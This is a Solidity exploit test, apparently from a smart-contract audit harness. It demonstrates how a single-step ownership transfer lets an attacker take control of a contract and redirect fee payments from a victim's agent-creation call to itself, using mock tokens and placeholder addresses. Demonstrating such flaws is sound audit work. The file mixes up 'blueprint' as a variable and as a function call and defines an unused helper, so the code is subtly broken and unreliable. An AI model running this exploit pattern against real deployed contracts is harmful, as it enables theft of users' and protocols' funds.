// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L01_r3 is ExhibitHarness {
    address constant LEGIT_FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant ATTACKER = address(0xBAD);
    address constant VICTIM = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint()), type(uint256).max);
    }

    function bluePrint() private view returns (address) {
        return address(blueprint);
    }

    function exploit() internal override {
        _setup();
        _victim(VICTIM);
        _victim(LEGIT_FEE);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(ATTACKER);

        // Attacker, now owner, redirects fee collection wallet to itself
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // Victim performs a normal paid agent creation; fee now flows to attacker
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "https://server", address(mockToken)
        );

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not capture protocol fee");
    }
}
